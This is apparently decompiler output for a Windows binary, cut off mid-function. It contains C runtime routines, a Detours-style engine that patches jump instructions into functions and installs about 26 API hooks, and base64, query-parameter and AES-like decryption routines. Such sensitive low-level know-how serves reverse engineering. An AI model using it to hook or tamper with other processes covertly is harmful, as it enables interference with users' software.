            v12 = (unsigned int)&frame + 0x83e - v10 & 0xfffffff0U;
            if (v12 == 0) {
              v11 = v12;
              goto LABEL_41a615;
            }
            *(int *)v12 = 52428;
            v11 = v12;
          }
          v11 += 8;
LABEL_41a615:
          goto LABEL_41a61f;
        }
      }
    }
    v12 = (int)&frame + 0x83e;
    v11 = 0;
LABEL_41a61f:
    if (v11 != 0) {
      *(_DWORD *)(v12 - 4) = v6;
      *(int *)(v12 - 8) = v11;
      *(int *)(v12 - 12) = a5;
      *(int *)(v12 - 16) = a4;
      *(int *)(v12 - 20) = 1;
      *(_DWORD *)(v12 - 24) = a8;
      length = MultiByteToWideChar(a8, 1, a4, a5, v11, v6);
      if (length == 0) {
        v14 = 0;
      }
      else {
        *(int *)(v12 - 4) = 0;
        v15 = v6;
        *(__int64 *)(v12 - 12) = v15;
        *(int *)(v12 - 16) = v11;
        *(_DWORD *)(v12 - 20) = a3;
        *(int *)(v12 - 24) = a2;
        v14 = sub_41b4cf(a2, a3, v11,*(int *)(v12 - 12),*(int *)(v12 - 8), 0);
        if (v14 != 0) {
          if ((a3 & 0x400) == 0) {
            if (v14 >= 1) {
              *(int *)(v12 - 4) = -32;
              if (0xffffffe0U / (unsigned int)v14 >= 2) {
                v16 = (unsigned int)v14 * 2;
                if (v16 + 8 > v16) {
                  v17 = (unsigned int)v14 * 2 + 8;
                  if (v17 > 1024) {
                    // never ran
                    *(_DWORD *)(v12 - 4) = v17;
                    v18 = sub_40efb1(v17);
                    if (v18 == 0) {
                      *(int *)(v12 - 4) = v11;
                      sub_41a7d4(v11);
                      return v14;
                    }
                    *(int *)v18 = 56797;
                  }
                  else {
                    v12 = v12 - v17 & 0xfffffff0U;
                    if (v12 == 0) {
                      *(int *)(v12 - 4) = v11;
                      sub_41a7d4(v11);
                      return v14;
                    }
                    *(int *)v12 = 52428;
                    v18 = v12;
                  }
                  v19 = v18 + 8;
                  goto LABEL_41a6e7;
                }
              }
            }
            v19 = 0;
LABEL_41a6e7:
            if (v19 != 0) {
              *(int *)(v12 - 4) = v14;
              *(int *)(v12 - 8) = v19;
              *(_DWORD *)(v12 - 12) = v6;
              *(int *)(v12 - 16) = v11;
              *(_DWORD *)(v12 - 20) = a3;
              *(int *)(v12 - 24) = a2;
              v20 = sub_41b4cf(a2, a3, v11, v6, v19, v14);
              if (v20 != 0) {
                *(int *)(v12 - 4) = 0;
                *(int *)(v12 - 8) = 0;
                if (a7 != 0) {
                  *(int *)(v12 - 12) = a7;
                  v21 = (int)v12 - 16;
                  *(int *)v21 = a6;
                }
                else {
                  // never ran
                  *(int *)(v12 - 12) = 0;
                  v21 = (int)v12 - 16;
                  *(int *)v21 = 0;
                }
                *(int *)(v21 - 4) = v14;
                *(int *)(v21 - 8) = v19;
                *(__int64 *)(v21 - 16) = a8;
                v14 = WideCharToMultiByte(*(int *)(v21 - 16),*(int *)(v21 - 12), v19, v14,*(int *)v21,*(int *)(v21 + 4),*(int *)(v21 + 8),*(int *)(v21 + 12));
                v12 = v21 + 16;
              }
              *(int *)(v12 - 4) = v19;
              sub_41a7d4(v19);
            }
          }
          else {
            // never ran
            if (a7 != 0 && a7 >= v14) {
              *(int *)(v12 - 4) = a7;
              *(int *)(v12 - 8) = a6;
              *(_DWORD *)(v12 - 12) = v6;
              *(int *)(v12 - 16) = v11;
              *(_DWORD *)(v12 - 20) = a3;
              *(int *)(v12 - 24) = a2;
              sub_41b4cf(a2, a3, v11, v6, a6, a7);
            }
          }
        }
      }
      *(int *)(v12 - 4) = v11;
      sub_41a7d4(v11);
      return v14;
    }
  }
  return 0;
}


int __cdecl sub_41a78e(int a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8, int a9)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  LocalFrame frame;

  sub_40fd7d(&frame, 0, a1);
  v1 = sub_41a545(&frame, a2, a3, a4, a5, a6, a7, a8, a9);
  if (frame.f_c == 0) {
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


void __cdecl sub_41a7d4(int a1)
{
  int v1;

  if (a1 == 0) {
    return;
  }
  v1 = a1 - 8;
  if (*(int *)v1 != 56797) {
    return;
  }
  sub_40e65e(v1);
  return;
}


int __cdecl sub_41a7f2(int a1, int a2, int a3, unsigned int a4, int a5, int a6, int a7)
{
  typedef struct {
    unsigned __int8 unknown_0[1039];
    int f_40f;
    int f_413;
    int f_417;
    int f_41b;
    int f_41f;
    int f_423;
  } LocalFrame;
  int v1;
  int v2;
  unsigned int v3;
  int v4;
  unsigned int v5;
  int v6;
  int v7;
  unsigned int v8;
  int v9;
  int v10;
  int v11;
  LocalFrame frame;

  if (a6 == 0) {
    // never ran
    a6 = *(int *)(*(int *)a1 + 4);
  }
  frame.f_423 = 0;
  *(__int64 *)((int)&frame + 0x41b) = a4;
  frame.f_417 = a3;
  v1 = (a7 != 0) * 8 + 1;
  frame.f_413 = v1;
  frame.f_40f = a6;
  v2 = MultiByteToWideChar(a6, v1, a3, frame.f_41b, frame.f_41f, 0);
  if (v2 != 0) {
    if (v2 >= 1 && (unsigned int)v2 <= 0x7ffffff0) {
      v3 = (unsigned int)v2 * 2;
      if (v3 + 8 > v3) {
        v4 = v2 * 2;
        v5 = (unsigned int)v4 + 8;
        if (v5 > 1024) {
          frame.f_423 = v5;
          v6 = sub_40efb1(v5);
          if (v6 == 0) {
            return 0;
          }
          *(int *)v6 = 56797;
          v7 = (int)&frame + 0x427;
        }
        else {
          v7 = (int)((int)&frame + 0x427 - (int)v5 & 0xfffffff0U);
          if (v7 == 0) {
            return 0;
          }
          *(int *)v7 = 52428;
          v6 = v7;
        }
        v8 = v6 + 8;
        goto LABEL_41a894;
      }
    }
    v7 = (int)&frame + 0x427;
    v8 = 0;
LABEL_41a894:
    if (v8 != 0) {
      v9 = v2 * 2;
      *(int *)(v7 - 4) = v9;
      *(__int64 *)(v7 - 12) = v8;
      sub_40f1b0(*(int *)(v7 - 12),(unsigned __int8)*(int *)(v7 - 8), v9);
      *(int *)(v7 - 4) = v2;
      *(_DWORD *)(v7 - 8) = v8;
      *(_DWORD *)(v7 - 12) = a4;
      *(int *)(v7 - 16) = a3;
      *(int *)(v7 - 20) = 1;
      *(int *)(v7 - 24) = a6;
      v10 = MultiByteToWideChar(a6, 1, a3, a4, v8, v2);
      if (v10 == 0) {
        v11 = 0;
      }
      else {
        *(int *)(v7 - 4) = a5;
        *(int *)(v7 - 8) = v10;
        *(_DWORD *)(v7 - 12) = v8;
        *(int *)(v7 - 16) = a2;
        v11 = GetStringTypeW(a2, v8, v10, a5);
      }
      *(_DWORD *)(v7 - 4) = v8;
      sub_41a7d4(v8);
      return v11;
    }
  }
  return 0;
}


int __cdecl sub_41a8ea(int a1, int a2, int a3, int a4, int a5, int a6, int a7)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  LocalFrame frame;

  sub_40fd7d(&frame, 0, a1);
  v1 = sub_41a7f2(&frame, a2, a3, a4, a5, a6, a7);
  if (frame.f_c == 0) {
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_41afb1(int a1)
{
  int v1;

  if (a1 != 0) {
    return HeapSize(dword_45be80, 0, a1);
  }
  v1 = sub_40f63d();
  *(int *)v1 = 22;
  sub_40f58e();
  return -1;
}


int __cdecl sub_41b4cf(int a1, int a2, int a3, int a4, int a5, int a6)
{
  int v1;
  int v2;

  v1 = dword_45e090 ^ dword_45a210;
  if (v1 != 0) {
    return (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int, int, int, int, int, int))v1)(0, 0, a1, a2, a3, a4, a5, a6, 0, 0, 0);
  }
  v2 = sub_41b351(a1);
  return LCMapStringW(v2, a2, a3, a4, a5, a6);
}


int __cdecl sub_41cbc0(void)
{

  return ((uint64_t (*)())sub_40e900)();
}


int __cdecl sub_4222fe(void)
{

  unk_45aee8 = (int)sub_424fd3;
  dword_45aee4[0] = (int)sub_424690;
  unk_45aeec = (int)sub_425064;
  unk_45aef0 = (int)sub_4250be;
  unk_45aef4 = (int)sub_425143;
  unk_45aef8 = (int)sub_424690;
  unk_45aefc = (int)sub_4246b1;
  unk_45af00 = (int)sub_42507c;
  unk_45af04 = (int)sub_424fe4;
  unk_45af08 = (int)sub_4250cf;
  return (int)sub_424690;
}


int __cdecl sub_425185(void)
{
  int v1;

  v1 = sub_426fa7(0, 65536, 0x30000);
  if (v1 != 0) {
    // never ran
    sub_40f5b9();
  }
  return 0;
}


int __cdecl sub_426fa7(int a1, unsigned int a2, unsigned int a3)
{
  __int64 v1;
  __int64 v2;
  int v3;

  if ((a2 & (a3 & 0xfff7ffffU) & 0xfcf0fce0U) == 0) {
    if (a1 == 0) {
      sub_428266();
    }
    else {
      // never ran
      v1 = sub_428266();
      *(int *)a1 = (int)v1;
    }
    return 0;
  }
  if (a1 != 0) {
    // never ran
    v2 = sub_428266();
    *(int *)a1 = (int)v2;
  }
  v3 = sub_40f63d();
  *(int *)v3 = 22;
  sub_40f58e();
  return 22;
}

// 0x28266 not written: a rounding of the floating point numbers that is computed


int __cdecl sub_428d30(unsigned int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  int v4;
  int v5;
  int var_28 [9];

  v1 = sub_428ed0(a2 - 65536);
  var_28[8] = v1;
  while (true) {
    v2 = (unsigned int)var_28[8];
    if (v2 <= a1) {
      break;
    }
    if (v2 < 0x50000000 || v2 > 0x80000000U) {
      sub_40f1b0(var_28, 0, 28);
      v3 = VirtualQuery(var_28[8], var_28, 28);
      if (v3 == 0) {
        break;
      }
      if (var_28[4] != 65536 || (unsigned int)var_28[3] < 65536) {
        // never ran
        v4 = sub_428ed0(var_28[1] - 65536);
        var_28[8] = v4;
      }
      else {
        v5 = VirtualAlloc(var_28[8], 65536, 0x3000, 64);
        var_28[7] = v5;
        if (v5 != 0) {
          return v5;
        }
        var_28[8] -= 65536;
      }
    }
    else {
      // never ran
      var_28[8] = 0x4fff0000;
    }
  }
  return 0;
}


int __cdecl sub_428ed0(int a1)
{

  if ((unsigned __int16)a1 == 0) {
    return a1;
  }
  return a1 - (unsigned int)(unsigned __int16)a1;
}


int __cdecl sub_428f30(unsigned int a1)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  unsigned int v9;

  if (a1 < 0x7ff80001) {
    v1 = 65536;
  }
  else {
    // never ran
    v1 = a1 - 0x7ff80000;
  }
  if (a1 > 0x7fffffff) {
    // never ran
    v2 = 0xfff80000U;
  }
  else {
    v2 = a1 + 0x7ff80000;
  }
  if (dword_45cc1c == 0 && dword_45cc18[0] != 0) {
    // never ran
    dword_45cc1c = dword_45cc18[0];
  }
  if (dword_45cc1c == 0 || (*(int *)(dword_45cc1c + 8) == 0 || (*(_DWORD *)(dword_45cc1c + 8) < v1 || v2 < *(_DWORD *)(dword_45cc1c + 8)))) {
    dword_45cc1c = dword_45cc18[0];
    while (true) {
      if (dword_45cc1c == 0) {
        v3 = a1 - (unsigned __int16)a1;
        if (v3 < 0x40000001) {
          v4 = 0;
        }
        else {
          v4 = sub_428d30(v1, v3 - 0x40000000);
        }
        if (v4 == 0 && v3 <= 0x3fffffff) {
          // never ran
          v4 = sub_428e00(v3 + 0x40000000, v2);
        }
        if (v4 == 0 && v3 >= 0x40000001) {
          // never ran
          v4 = sub_428e00(v3 - 0x40000000, v3);
        }
        if (v4 == 0 && v3 <= 0x3fffffff) {
          // never ran
          v4 = sub_428d30(v3, v3 + 0x40000000);
        }
        if (v4 == 0) {
          // never ran
          v4 = sub_428d30(v1, v3);
        }
        if (v4 == 0) {
          // never ran
          v4 = sub_428e00(v3, v2);
        }
        if (v4 == 0) {
          return 0;
        }
        dword_45cc1c = v4;
        *(int *)v4 = 0x52727464;
        *(int *)(dword_45cc1c + 8) = 0;
        *(int *)(dword_45cc1c + 4) = dword_45cc18[0];
        v5 = dword_45cc1c;
        dword_45cc18[0] = v5;
        v6 = 0;
        for (v7 = 908; v7 >= 2; v7--) {
          v8 = v7 * 72;
          *(int *)(v5 + v8 + 136) = v6;
          v6 = v8 + v5 + 72;
        }
        *(int *)(dword_45cc1c + 8) = v6;
        break;
      }
      if (dword_45cc1c != 0 && (*(int *)(dword_45cc1c + 8) != 0 && (*(_DWORD *)(dword_45cc1c + 8) >= v1 && v2 >= *(_DWORD *)(dword_45cc1c + 8)))) {
        break;
      }
      dword_45cc1c = *(int *)(dword_45cc1c + 4);
    }
  }
  v9 = *(_DWORD *)(dword_45cc1c + 8);
  if (v9 < v1 || v2 < v9) {
    return 0;
  }
  *(int *)(dword_45cc1c + 8) = *(int *)(v9 + 64);
  sub_40f1b0(v9, 204, 72);
  return v9;
}


int __cdecl sub_429210(int a1)
{

  if (*(_BYTE *)a1 == 235 || (*(_BYTE *)a1 == 233 || (*(_BYTE *)a1 == 224 || (*(_BYTE *)a1 == 194 || (*(_BYTE *)a1 == 195 || *(_BYTE *)a1 == 204))))) {
    return 1;
  }
  if (*(_BYTE *)a1 == 255 && *(_BYTE *)(a1 + 1) == '%') {
    return 1;
  }
  if ((*(_BYTE *)a1 == '&' || (*(_BYTE *)a1 == '.' || (*(_BYTE *)a1 == '6' || (*(_BYTE *)a1 == 227 || (*(_BYTE *)a1 == 'd' || *(_BYTE *)a1 == 'e'))))) && (*(_BYTE *)(a1 + 1) == 255 && *(_BYTE *)(a1 + 2) == '%')) {
    return 1;
  }
  return 0;
}


int __cdecl sub_429450(unsigned int a1, unsigned int a2)
{

  while (a2 > a1) {
    *(_BYTE *)a1 = 204;
    a1++;
  }
  return a1;
}


__int64 __cdecl sub_429480(int a1, int a2)
{
  int v1;

  v1 = a1 + 5;
  *(_BYTE *)a1 = 233;
  *(int *)(a1 + 1) = a2 - v1;
  return CONCAT44((unsigned int)v1,(unsigned int)v1);
}

// 0x294f0 not written: an address of the stack that was not seen as such: -88


int __cdecl sub_4296c0(void)
{
  int process;
  int v2;
  int v3;
  int var_10 [3];

  process = GetCurrentProcess();
  var_10[1] = process;
  v2 = dword_45cc18[0];
  var_10[2] = v2;
  while (true) {
    v3 = var_10[2];
    if (v3 == 0) {
      break;
    }
    VirtualProtect(v3, 65536, 32, var_10);
    v2 = FlushInstructionCache(var_10[1], var_10[2], 65536);
    var_10[2] = *(int *)(var_10[2] + 4);
  }
  return v2;
}


int __cdecl sub_429720(int a1, int a2)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;

  if (a1 == 0) {
    return 0;
  }
  if (a2 != 0) {
    // never ran
    *(int *)a2 = 0;
  }
  if (*(_BYTE *)a1 == 255 && *(_BYTE *)(a1 + 1) == '%') {
    v1 = *(int *)(a1 + 2);
    v2 = sub_4294f0();
    if ((unsigned __int8)v2 != 0) {
      a1 = *(int *)v1;
    }
  }
  if (*(_BYTE *)a1 == 235) {
    // never ran
    v3 = a1 + *(char *)(a1 + 1);
    a1 = v3 + 2;
    if (*(_BYTE *)a1 != 255 || *(_BYTE *)(v3 + 3) != '%') {
      if (*(_BYTE *)a1 == 233) {
        a1 = v3 + *(int *)(v3 + 3) + 7;
      }
    }
    else {
      v4 = *(int *)(v3 + 4);
      v5 = sub_4294f0();
      if ((unsigned __int8)v5 != 0) {
        a1 = *(int *)v4;
      }
    }
  }
  return a1;
}


int __cdecl sub_429880(void)
{
  int v1;
  int v2;
  int var_C [2];

  v1 = dword_45cc18[0];
  var_C[1] = v1;
  while (true) {
    v2 = var_C[1];
    if (v2 == 0) {
      break;
    }
    v1 = VirtualProtect(v2, 65536, 64, var_C);
    var_C[1] = *(int *)(var_C[1] + 4);
  }
  return v1;
}


int __stdcall sub_4298c0(int a1, int a2)
{

  return sub_4298e0(a1, a2, 0, 0, 0);
}

// 0x298e0 not written: it reads or writes past a variable of the stack, at 0x429ae2


int __stdcall sub_429ce0(int a1, int a2)
{

  return sub_429720(a1, a2);
}


int __cdecl sub_42a020(void)
{
  int thread_id;
  int v2;

  if (unk_45cc04 != 0) {
    return 4317;
  }
  thread_id = GetCurrentThreadId();
  v2 = _InterlockedCompareExchange((int *)&unk_45cc04, thread_id, 0);
  if (v2 != 0) {
    return 4317;
  }
  dword_45cc14 = 0;
  dword_45cc10 = 0;
  dword_45cc08 = 0;
  dword_45cc0c = 0;
  sub_429880();
  return 0;
}


int __cdecl sub_42a090(void)
{

  return sub_42a0a0(0);
}

// 0x2a0a0 not written: a value nobody can tell (a register left by a call)


int __stdcall sub_42a500(int a1)
{
  int thread;
  int v2;
  int v3;
  int error_code;

  if (dword_45cc08 != 0) {
    return dword_45cc08;
  }
  thread = GetCurrentThread();
  if (a1 == thread) {
    return 0;
  }
  v2 = sub_42b264(8);
  if (v2 != 0) {
    v3 = SuspendThread(a1);
    if (v3 != -1) {
      *(int *)(v2 + 4) = a1;
      *(int *)v2 = dword_45cc10;
      dword_45cc10 = v2;
      return 0;
    }
    error_code = GetLastError();
  }
  else {
    // never ran
    error_code = 8;
  }
  if (v2 != 0) {
    // never ran
    sub_42b2da(v2);
  }
  dword_45cc08 = error_code;
  dword_45cc0c = 0;
  return error_code;
}


int __fastcall sub_42abc0(int a1, int a2, int a3, int a4)
{

  *(int *)a1 = 0;
  *(int *)(a1 + 4) = 0;
  *(int *)(a1 + 8) = 0;
  if (a3 == 0) {
    a3 = a1 + 24;
  }
  *(int *)(a1 + 12) = a3;
  if (a4 == 0) {
    // never ran
    a4 = a1 + 20;
  }
  *(int *)(a1 + 16) = a4;
  *(int *)*(int *)(a1 + 12) = 0;
  *(int *)*(int *)(a1 + 16) = 0;
  return a1;
}


int __fastcall sub_42ac50(int a1, int a2, int a3, int a4, int a5, int a6, unsigned int a7)
{
  int v1;
  int v2;
  int v3;

  v1 = a3 + a6;
  if (a7 < 1 || a7 > 8) {
    v2 = 0;
  }
  else {
    switch(a7) {
    case 1:
      // never ran
      v2 = *(char *)v1;
      break;
    case 2:
      // never ran
      v2 = *(short *)v1;
      break;
    case 3:
    case 5:
    case 6:
    case 7:
      v2 = 0;
      break;
    case 4:
      v2 = *(int *)v1;
      break;
    case 8:
      // never ran
      v2 = *(int *)v1;
      break;
    }
  }
  v3 = v2 - (a3 - a4);
  if (a7 < 1 || a7 > 8) {
    return a4 + a5 + v2;
  }
  switch(a7) {
  case 1:
    *(_BYTE *)v1 = (unsigned __int8)v3;
    if (v3 < -128 || v3 > 127) {
      // never ran
      *(int *)*(int *)(a1 + 16) = 3;
    }
    return a4 + a5 + v2;
  case 2:
    *(_WORD *)v1 = (unsigned __int16)v3;
    if (v3 < -32768 || v3 > 0x7fff) {
      // never ran
      *(int *)*(int *)(a1 + 16) = 2;
    }
    return a4 + a5 + v2;
  case 3:
  case 5:
  case 6:
  case 7:
    return a4 + a5 + v2;
  case 4:
    *(int *)v1 = v3;
    return a4 + a5 + v2;
  case 8:
    *(int *)v1 = v3;
    return a4 + a5 + v2;
  }
}

// 0x2ae30 not written: a call through an address that may take ecx or edx


int __stdcall sub_42af50(int a1, int a2, int a3, int a4, int a5)
{
  _BYTE var_64 [92];

  sub_42abc0(var_64, 0, a4, a5);
  return (int)sub_42ae30(a1, a3);
}

// 0x2b0aa is the import IsProcessorFeaturePresent


int __cdecl sub_42b264(int a1)
{
  int v1;
  int v2;
  int var_14_1;
  int var_8_1;

  while (true) {
    v1 = sub_40efb1(a1);
    if (v1 != 0) {
      break;
    }
    v2 = sub_40f783(a1);
    if (v2 == 0) {
      // never ran
      var_8_1 = (int)"bad allocation";
      sub_42b3a8(&var_14_1, 0,&var_8_1, 1);
      var_14_1 = (int)&off_448660;
      sub_42b551(&var_14_1,&byte_44b8d4);
    }
  }
  return v1;
}


void __cdecl sub_42b2da(int a1)
{

  sub_40e65e(a1);
  return;
}


int __cdecl sub_40101e(int a1)
{

  return TerminateThread(a1, 0);
}


static int part1_FUN_401028(char a1, int a2)
{
  int v1;

  if (a1 != '=') {
    v1 = *(char *)(a1 + a2);
  }
  else {
    v1 = 0;
  }
  return v1;
}


int __cdecl sub_401028(int a1, unsigned int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  char v8;
  int v9;
  char v10;
  int v11;
  char v12;
  int v13;
  char v14;
  int v15;
  int v16;
  unsigned int v17;
  unsigned int v18;

  v1 = dword_45be4c;
  if (v1 == 0) {
    // never ran
    v1 = sub_40efb1(256);
    dword_45be4c = v1;
    if (v1 == 0) {
      return 0;
    }
    for (v2 = 0; v2 < 64; v2++) {
      *(_BYTE *)((unsigned int)*(_BYTE *)(v2 + (int)&byte_45a158) + v1) = (unsigned __int8)v2;
    }
  }
  if ((unsigned __int8)(a2 & 3) != 0) {
    // never ran
    return 0;
  }
  v3 = (int)(a2 >> 2) * 3;
  *(int *)a3 = v3;
  if (*(_BYTE *)(a1 + a2 - 1) == '=') {
    // never ran
    *(int *)a3 = v3 - 1;
  }
  if (*(_BYTE *)(a1 + a2 - 2) == '=') {
    // never ran
    (*(int *)a3)--;
  }
  v4 = *(_DWORD *)a3;
  v5 = sub_40efb1(v4);
  if (v5 == 0) {
    // never ran
    return 0;
  }
  v6 = 0;
  for (v7 = 0; v7 < a2; v7 += 4) {
    // never ran
    v8 = *(char *)(v7 + a1);
    v9 = part1_FUN_401028(v8, v1);
    v10 = *(char *)(v7 + a1 + 1);
    v11 = part1_FUN_401028(v10, v1);
    v12 = *(char *)(v7 + a1 + 2);
    v13 = part1_FUN_401028(v12, v1);
    v14 = *(char *)(v7 + a1 + 3);
    v15 = part1_FUN_401028(v14, v1);
    v16 = (((v9 << 6) + v11 << 6) + v13 << 6) + v15;
    if (v4 > v6) {
      *(_BYTE *)(v6 + v5) = (unsigned __int8)((unsigned int)v16 >> 16);
      v17 = v6 + 1;
      if (v4 <= v17) {
        v6 = v17;
      }
      else {
        *(_BYTE *)(v6 + v5 + 1) = (unsigned __int8)((unsigned int)v16 >> 8);
        v18 = v6 + 2;
        if (v4 <= v18) {
          v6 = v18;
        }
        else {
          *(_BYTE *)(v6 + v5 + 2) = (unsigned __int8)v16;
          v6 += 3;
        }
      }
    }
  }
  return v5;
}


int __cdecl sub_40105a(void)
{
  int thread;

  sub_42a020();
  thread = GetCurrentThread();
  sub_42a500(thread);
  sub_429d00(&byte_45bd88, sub_401118);
  sub_429d00(&byte_45bd38, sub_401145);
  sub_429d00(&byte_45bd60, sub_401082);
  sub_429d00(&byte_45bd3c, sub_401078);
  sub_429d00(&byte_45bd44, sub_401032);
  sub_429d00(&byte_45bd34, sub_40114f);
  sub_429d00(&byte_45bd74, sub_4010e6);
  sub_429d00(&byte_45bd30, sub_40104b);
  sub_429d00(&byte_45bd64, sub_401023);
  sub_429d00(&byte_45bd78, sub_401014);
  sub_429d00(&byte_45bd84, sub_401005);
  sub_429d00(&byte_45bd58, sub_401091);
  sub_429d00(&byte_45bd70, sub_40109b);
  sub_429d00(&byte_45bd7c, sub_40111d);
  sub_429d00(&byte_45bd48, sub_401055);
  sub_429d00(&byte_45bd40, sub_401122);
  sub_429d00(&byte_45bd54, sub_40102d);
  sub_429d00(&byte_45bd68, sub_4010d2);
  sub_429d00(&byte_45bd6c, sub_40112c);
  sub_429d00(&byte_45bd5c, sub_4010f0);
  sub_429d00(&byte_45bd2c, sub_40100a);
  sub_429d00(&byte_45bd50, sub_4010ff);
  sub_429d00(&byte_45bd80, sub_401037);
  sub_429d00(&byte_45bd4c, sub_401087);
  sub_429d00(&dword_45bcf0, sub_401019);
  sub_429d00(&dword_45bcf4, sub_4010b9);
  return sub_42a090() == 0;
}


int __cdecl sub_401069(int a1)
{
  int v1;
  unsigned __int16 v2;
  unsigned __int16 v3;

  if (*(_WORD *)a1 != 0) {
    // never ran
    v1 = a1;
    while (*(_WORD *)a1 != 0) {
      v2 = *(_WORD *)a1;
      if (v2 == 37) {
        if (*(_WORD *)(a1 + 2) == 51) {
          v3 = *(_WORD *)(a1 + 4);
          if (v3 == 68 || v3 == 100) {
            v2 = 61;
          }
        }
        a1 += 6;
      }
      else {
        a1 += 2;
        if (v2 == 45) {
          v2 = 43;
        }
        else if (v2 == 95) {
          v2 = 47;
        }
      }
      *(_WORD *)v1 = v2;
      v1 += 2;
    }
    a1 = v1;
  }
  *(_WORD *)a1 = 0;
  return 0;
}


int __cdecl sub_401073(int a1, int a2)
{
  int v1;
  int v2;
  unsigned __int16 v3;
  int v4;
  int var_4;

  var_4 = 0;
  if (a1 == 0 || *(_WORD *)a1 != 63) {
    // never ran
    return 0;
  }
  if (a2 == 0) {
    // never ran
    return 0;
  }
  *(int *)a2 = 0;
  *(int *)(a2 + 4) = 0;
  *(int *)(a2 + 8) = 0;
  v1 = sub_40f07e(a1 + 2);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  v2 = sub_40f0d1(v1,&byte_43f9cc,&var_4);
  while (v2 != 0) {
    // never ran
    v3 = *(_WORD *)v2;
    if (v3 == 101) {
      if (*(_WORD *)(v2 + 2) != 61) {
        goto LABEL_408112;
      }
      v4 = v2 + 4;
      *(int *)(a2 + 8) = v4;
    }
    else {
      if (v3 != 107 || *(_WORD *)(v2 + 2) != 61) {
        goto LABEL_408112;
      }
      v4 = v2 + 4;
      *(int *)(a2 + 4) = v4;
    }
    sub_401069(v4);
LABEL_408112:
    v2 = sub_40f0d1(0,&byte_43f9cc,&var_4);
  }
  if (*(int *)(a2 + 8) == 0 || *(int *)(a2 + 4) == 0) {
    // never ran
    sub_40e65e(v1);
    return 0;
  }
  *(int *)a2 = v1;
  return 1;
}


int __cdecl sub_40108c(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int index;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  unsigned int v12;
  int v13;
  unsigned int v14;
  unsigned int v15;
  int v16;
  unsigned int v17;
  unsigned int v18;
  int v19;
  unsigned int v20;
  unsigned int v21;
  int v22;
  unsigned int v23;
  int v24;

  v1 = sub_401096(a1, a2, a3);
  v2 = v1 * 4;
  if (v2 >= 1) {
    // never ran
    v3 = a1 + 8;
    v4 = a1 + v1 * 16 + 8;
    for (index = 0; index < v2; index += 4) {
      v6 = *(int *)(v3 - 8);
      *(int *)(v3 - 8) = *(int *)(v4 - 8);
      *(int *)(v4 - 8) = v6;
      v7 = *(int *)(v3 - 4);
      *(int *)(v3 - 4) = *(int *)(v4 - 4);
      *(int *)(v4 - 4) = v7;
      v8 = *(int *)v3;
      *(int *)v3 = *(int *)v4;
      *(int *)v4 = v8;
      v9 = *(int *)(v3 + 4);
      *(int *)(v3 + 4) = *(int *)(v4 + 4);
      *(int *)(v4 + 4) = v9;
      v3 += 16;
      v4 -= 16;
      v2 -= 4;
    }
  }
  if (v1 < 2) {
    // never ran
    return v1;
  }
  v10 = a1 + 2;
  v11 = v1 - 1;
  do {
    // never ran
    v12 = *(_DWORD *)(v10 + 14);
    v13 = v10 + 16;
    v14 = *(_DWORD *)((unsigned int)*(_BYTE *)((v12 >> 24) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)(v10 + 15) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4415d0);
    v15 = *(_DWORD *)(v10 + 18);
    v16 = (int)v14 ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)v13 * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4411d0) ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)(unsigned __int8)v12 * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4419d0);
    *(int *)(v10 + 14) = v16;
    v17 = *(_DWORD *)((unsigned int)*(_BYTE *)((v15 >> 24) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)(v10 + 19) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4415d0);
    v18 = *(_DWORD *)(v10 + 22);
    v19 = (int)v17 ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)(v10 + 20) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4411d0) ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)(unsigned __int8)v15 * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4419d0);
    *(int *)(v10 + 18) = v19;
    v20 = *(_DWORD *)((unsigned int)*(_BYTE *)((v18 >> 24) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)(v10 + 23) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4415d0);
    v21 = *(_DWORD *)(v10 + 26);
    v22 = (int)v20 ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)(v10 + 24) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4411d0) ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)(unsigned __int8)v18 * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4419d0);
    *(int *)(v10 + 22) = v22;
